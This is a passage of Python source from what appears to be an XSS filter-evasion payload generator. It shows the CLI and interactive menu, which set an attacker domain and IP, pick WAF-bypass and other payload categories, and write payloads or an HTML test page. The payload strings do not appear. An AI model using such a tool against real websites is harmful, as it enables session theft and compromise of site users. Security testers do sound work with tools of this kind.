        payload = generator.get_payload(args.generate)
        if payload:
            print(f"\n[{args.generate}]")
            print("-" * 40)
            print(payload)
        else:
            print(f"[!] Payload '{args.generate}' not found")
            print("Use -l to list all payloads")
        return
    
    if args.html:
        generator.generate_html_test_page()
        return
    
    if args.category or args.output:
        categories = None
        if args.category:
            if args.category == 'all':
                categories = None
            elif args.category == 'basic':
                categories = ['1_', '2_', '3_', '4_', '5_']
            elif args.category == 'img':
                categories = ['8_', '9_', '10_', '11_', '12_', '13_', '14_', '15_', '16_']
            elif args.category == 'style':
                categories = ['39_', '40_', '41_', '42_', '43_', '44_', '45_', '46_', '47_', '48_', '49_', '50_']
            elif args.category == 'meta':
                categories = ['70_', '71_', '72_', '73_']
            elif args.category == 'waf':
                categories = ['100_', '101_', '102_', '103_', '104_', '105_', '106_', '107_', '108_', '109_', '110_', '111_', '112_', '113_']
            elif args.category == 'url':
                categories = ['80_', '81_', '82_', '83_', '84_', '85_', '86_', '87_', '88_', '89_', '90_', '91_']
        
        filename = args.output or "xss_payloads.txt"
        generator.save_payloads_to_file(filename, categories)
        return
    
    # Default: show help
    parser.print_help()


def interactive_mode(generator):
    """Interactive mode for generating payloads"""
    print("\n" + "=" * 60)
    print("XSS Filter Evasion Payload Generator - Interactive Mode")
    print("=" * 60)
    print(f"Current Domain: {generator.attacker_domain}")
    print(f"Current IP: {generator.attacker_ip}")
    print("-" * 60)
    
    while True:
        print("\nOptions:")
        print("  1. List all payloads")
        print("  2. Generate a payload")
        print("  3. Generate all payloads to file")
        print("  4. Generate HTML test page")
        print("  5. Change attacker domain")
        print("  6. Change attacker IP")
        print("  7. Generate by category")
        print("  8. Exit")
        
        choice = input("\nEnter choice (1-8): ").strip()
        
        if choice == '1':
            descriptions = generator.list_payloads()
            print("\nAvailable Payloads:")
            print("-" * 60)
            for key, desc in descriptions.items():
                print(f"  {key:30s} - {desc}")
            print(f"\nTotal: {len(descriptions)} payloads")
        
        elif choice == '2':
            key = input("Enter payload key: ").strip()
            payload = generator.get_payload(key)
            if payload:
                print(f"\n[{key}]")
                print("-" * 40)
                print(payload)
                save = input("\nSave to file? (y/n): ").strip().lower()
                if save == 'y':
                    filename = input("Filename (default: payload.txt): ").strip() or "payload.txt"
                    with open(filename, 'w') as f:
                        f.write(payload)
                    print(f"[+] Saved to {filename}")
            else:
                print(f"[!] Payload '{key}' not found")
        
        elif choice == '3':
            filename = input("Filename (default: xss_payloads.txt): ").strip() or "xss_payloads.txt"
            generator.save_payloads_to_file(filename)
        
        elif choice == '4':
            filename = input("Filename (default: xss_test.html): ").strip() or "xss_test.html"
            generator.generate_html_test_page(filename)
        
        elif choice == '5':
            new_domain = input("Enter attacker domain: ").strip()
            if new_domain:
                generator.attacker_domain = new_domain
                print(f"[+] Domain updated to: {new_domain}")
        
        elif choice == '6':
            new_ip = input("Enter attacker IP: ").strip()
            if new_ip:
                generator.attacker_ip = new_ip
                print(f"[+] IP updated to: {new_ip}")
        
        elif choice == '7':
            print("\nCategories:")
            print("  basic, img, style, meta, waf, url, all")
            cat = input("Enter category: ").strip().lower()
            categories = {
                'basic': ['1_', '2_', '3_', '4_', '5_'],
                'img': ['8_', '9_', '10_', '11_', '12_', '13_', '14_', '15_', '16_'],
                'style': ['39_', '40_', '41_', '42_', '43_', '44_', '45_', '46_', '47_', '48_', '49_', '50_'],
                'meta': ['70_', '71_', '72_', '73_'],
                'waf': ['100_', '101_', '102_', '103_', '104_', '105_', '106_', '107_', '108_', '109_', '110_', '111_', '112_', '113_'],
                'url': ['80_', '81_', '82_', '83_', '84_', '85_', '86_', '87_', '88_', '89_', '90_', '91_'],
                'all': None
            }
            if cat in categories:
                cat_list = categories[cat]
                filename = input("Filename (default: xss_payloads.txt): ").strip() or "xss_payloads.txt"
                generator.save_payloads_to_file(filename, cat_list)
            else:
                print(f"[!] Invalid category: {cat}")
        
        elif choice == '8':
            print("Exiting...")
            break
        
        else:
            print("[!] Invalid choice")


if __name__ == "__main__":
    main()
